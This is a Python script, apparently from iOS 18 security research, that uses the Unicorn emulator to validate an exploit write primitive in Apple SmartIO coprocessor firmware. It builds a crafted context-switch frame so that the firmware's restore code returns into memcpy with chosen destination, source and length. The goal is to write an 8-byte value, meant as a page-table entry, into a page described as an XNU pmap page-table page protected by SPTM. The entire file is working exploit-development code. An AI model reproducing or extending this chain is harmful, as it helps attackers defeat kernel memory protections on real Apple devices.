#!/usr/bin/env python3
"""fw_write_primitive_sim.py — Unicorn 端到端验证 SmartIO 写原语（代码级闭环，无硬件）

模拟整条链：
  1. 布置攻击帧（按我们 exploit 的字段值，非哨兵）
  2. 从调度器恢复段 0x849c 执行到 ERET（真实的上下文恢复代码）
  3. ERET 后 PC=ELR=memcpy(0x77e8)，x0/x1/x2 已由恢复段从帧里装载
  4. 跑 memcpy → ret 到 x30=dead_loop(0x8840)
  5. 检查目标页是否被写入期望的 8 字节

验证的是"帧字段 → 系统寄存器 → memcpy 执行 → 内存写入"这条链的
**代码正确性**（不含"协处理器能写 SPTM 保护页"这一运行时前提）。
"""
import struct
from unicorn import *
from unicorn.arm64_const import *

FW = '/Users/mac/Downloads/ios18/sptm_work/coproc/new_smartio.bin'
FO = 0x401d

# 固件内地址（VM）
RESTORE_START = 0x849c   # 调度器恢复段（0x348 切换帧）
MEMCPY        = 0x77e8
DEAD_LOOP     = 0x8840

# 模拟内存布局
FRAME   = 0x100000000
TARGET  = 0x300000000   # 假想"被映射进来的目标页"（XNU pmap 页表页）
SRC     = 0x300001000   # 固件镜像内的 scratch（源）
STACK   = 0x200000000 + 0x70000

MAGIC = 0x4142434445464748  # 要写入的标记值

def build_frame(mu):
    """按 exploit 的实际字段值布置帧"""
    def poke(off, val):
        mu.mem_write(FRAME + off, struct.pack('<Q', val))
    poke(0x000, TARGET)      # x0 = dst
    poke(0x008, SRC)         # x1 = src
    poke(0x010, 8)           # x2 = len
    poke(0x0E8, 0x7777777777007777)  # x29 watermark
    poke(0x0F0, DEAD_LOOP)   # x30 = dead loop
    poke(0x0F8, STACK)       # SP 槽（切换帧语义：sp_el0）
    poke(0x100, MEMCPY)      # ELR = memcpy
    poke(0x108, 0x3C4)       # SPSR
    poke(0x110, 0x300000)    # CPACR
    poke(0x118, 0x10)        # FPSR (FPCR@0x120 = 0)
    # 其余（GPR x3+ / q 寄存器）保持 0

def main():
    d = open(FW, 'rb').read()
    mu = Uc(UC_ARCH_ARM64, UC_MODE_ARM)
    mu.mem_map(0, 0x40000)                      # __TEXT (+ slack)
    mu.mem_write(0, d[FO:FO + 0x1c000])
    mu.mem_map(0x100000000, 0x10000)            # 帧
    mu.mem_map(0x300000000, 0x10000)            # 目标/源
    mu.mem_map(0x200000000, 0x100000)           # 栈

    # 源页写入标记值（模拟 scratch 里的 pte_to_store）
    mu.mem_write(SRC, struct.pack('<Q', MAGIC))
    # 目标页清零
    mu.mem_write(TARGET, b'\x00' * 16)

    build_frame(mu)

    # 阶段 1：调度器恢复段
    mu.reg_write(UC_ARM64_REG_X1, FRAME)   # 帧基址（0x849c 会 +0x110）
    mu.reg_write(UC_ARM64_REG_X0, 1)       # !=2 → 写 sp_el0; !=0 → add sp,#0x348
    mu.reg_write(UC_ARM64_REG_SP, STACK)

    elr = {}
    def hook_restore(uc, address, size, user_data):
        if address == 0x8500:      # msr elr_el1, x5
            elr['elr'] = uc.reg_read(UC_ARM64_REG_X5)
        elif address == 0x8560:    # ERET
            uc.emu_stop()
    h1 = mu.hook_add(UC_HOOK_CODE, hook_restore, None, 0x849c, 0x8564)
    mu.emu_start(RESTORE_START, 0x8564, count=2000)

    got_elr = elr.get('elr')
    x0 = mu.reg_read(UC_ARM64_REG_X0)
    x1 = mu.reg_read(UC_ARM64_REG_X1)
    x2 = mu.reg_read(UC_ARM64_REG_X2)
    x30 = mu.reg_read(UC_ARM64_REG_X30)
    print('== 阶段 1：调度器恢复段（0x849c → ERET） ==')
    print(f'  ELR      = {got_elr:#x}      (期望 {MEMCPY:#x})  {"OK" if got_elr == MEMCPY else "MISMATCH"}')
    print(f'  x0(dst)  = {x0:#x}  {"OK" if x0 == TARGET else "MISMATCH"}')
    print(f'  x1(src)  = {x1:#x}  {"OK" if x1 == SRC else "MISMATCH"}')
    print(f'  x2(len)  = {x2}            {"OK" if x2 == 8 else "MISMATCH"}')
    print(f'  x30      = {x30:#x}      (期望 {DEAD_LOOP:#x})  {"OK" if x30 == DEAD_LOOP else "MISMATCH"}')

    if not (got_elr == MEMCPY and x0 == TARGET and x1 == SRC and x2 == 8 and x30 == DEAD_LOOP):
        print('>> 恢复段装载结果与预期不符，中止')
        return 1

    # 阶段 2：ERET 后执行 memcpy（Unicorn 不模拟 ERET 的异常返回，手动置 PC）
    mu.hook_del(h1)
    mu.reg_write(UC_ARM64_REG_PC, got_elr)
    mu.reg_write(UC_ARM64_REG_SP, STACK)   # 用帧里恢复出的 SP
    hit = {'dead': False}
    def hook_second(uc, address, size, user_data):
        if address == DEAD_LOOP:
            hit['dead'] = True
            uc.emu_stop()
    mu.hook_add(UC_HOOK_CODE, hook_second)
    try:
        mu.emu_start(MEMCPY, DEAD_LOOP, count=50000)
    except UcError as e:
        print(f'  [模拟终止: {e}] pc={mu.reg_read(UC_ARM64_REG_PC):#x}')

    written = struct.unpack('<Q', mu.mem_read(TARGET, 8))[0]
    pc_end = mu.reg_read(UC_ARM64_REG_PC)
    print('== 阶段 2：memcpy 执行 → ret 到 dead_loop ==')
    print(f'  到达 dead_loop(0x8840): {hit["dead"] or pc_end == DEAD_LOOP}  (PC={pc_end:#x})')
    print(f'  目标页 8 字节            = {written:#x}')
    print(f'  期望值                   = {MAGIC:#x}  {"OK ✓ 写原语代码级闭环成立" if written == MAGIC else "MISMATCH ✗"}')
    return 0 if (written == MAGIC) else 1

if __name__ == '__main__':
    raise SystemExit(main())
